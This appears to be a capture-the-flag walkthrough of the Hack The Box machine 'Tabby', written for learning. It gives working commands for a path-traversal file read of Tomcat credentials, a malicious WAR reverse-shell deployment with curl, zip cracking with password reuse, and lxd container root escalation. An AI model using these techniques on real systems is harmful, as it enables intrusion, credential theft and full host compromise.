---
title: "Hackthebox Tabby Walkthrough"
description: "Hackthebox Tabby Walkthrough"
date: 2026-12-04 10:00:00 +0530
categories: [Walkthrough]
tags: [hackthebox,Tabby,Walkthrough,Linux]
image :
    path : /assets/img/tabby/banner.png
---

- Tabby is a Linux Easy Level Machine running a Tomcat server behind a simple web app . we use a local file inclusion to read the tomcat credentials , deploy a malicious WAR file for a shell , crack a backup zip to pivot to the ash user , and finally abuse membership in the lxd group to mount the host filesystem as root .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

- as always starting with nmap and adding megahosting.htb to my hosts file . the site is a hosting company page , and one of the links loads content through a file parameter .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/tabby]
└─$ ffuf -w /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt:FUZZ -u http://megahosting.htb/news.php?FUZZ=nothing -fs 0
```

![](/assets/img/tabby/20260102075849.png)

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

- the news.php page takes a file parameter and is vulnerable to a local file inclusion . there is a Tomcat instance on 8080 , so the thing to read is its users config . the standard path did not return anything , but the tomcat9 install keeps it under /usr/share/tomcat9/etc , and reading that leaked the manager credentials .

```
view-source:http://megahosting.htb/news.php?file=../../../../../../usr/share/tomcat9/etc/tomcat-users.xml
```

```
<user username="tomcat" password="$3cureP4s5w0rd123!" roles="admin-gui,manager-script"/>
```

```
tomcat:$3cureP4s5w0rd123!
```

- the account has the manager-script role , which lets me deploy a WAR application through the text manager interface . so i built a malicious WAR reverse shell and deployed it with curl .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/tabby]
└─$ curl -u tomcat:'$3cureP4s5w0rd123!' --upload-file  shell.war "http://10.129.4.217:8080/manager/text/deploy?path=/shell&update=true"
OK - Deployed application at context path [/shell]
```

- browsing to the deployed app fired the shell back to my listener as the tomcat user .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/tabby]
└─$ nc -nvlp 1234   
whoami
tomcat
```

- enumerating the web files i found a backup zip in /var/www/html/files . i pulled it down , and it was password protected , so i cracked it with hashcat's PKZIP mode .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/tabby]
└─$ hashcat -m 17225 hash_final.txt /usr/share/wordlists/rockyou.txt
$pkzip$...$/pkzip$:admin@it
```

- that zip password turned out to be the password for the ash user too , so i switched to ash and read the user flag .

```
tomcat@tabby:/var/lib/tomcat9$ su ash
Password: admin@it
ash@tabby:~$ cat user.txt
```

```
ash:admin@it
```

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

- checking ash's groups , he is a member of the lxd group . that is a well known privilege escalation path , because lxd lets us launch a container and mount the host's root filesystem inside it with full privileges .

```
uid=1000(ash) gid=1000(ash) groups=1000(ash),4(adm),24(cdrom),30(dip),46(plugdev),116(lxd)
```

- i built a small alpine image on my machine , transferred it over , imported it , and initialised lxd . then i created a privileged container with the host root bind mounted inside it .

```
ash@tabby:~$ /snap/bin/lxc image import ./alpine-v3.23-x86_64-20260101_2312.tar.gz --alias myimage
ash@tabby:~$ /snap/bin/lxc init myimage ignite -c security.privileged=true
ash@tabby:~$ /snap/bin/lxc config device add ignite mydevice disk source=/ path=/mnt/root recursive=true
ash@tabby:~$ /snap/bin/lxc start ignite
ash@tabby:~$ /snap/bin/lxc exec ignite /bin/sh
```

- inside the container i am root , and the host filesystem is mounted at /mnt/root , so reading the root flag was the last step .

```
/mnt/root/root # cat root.txt
```

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------

I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
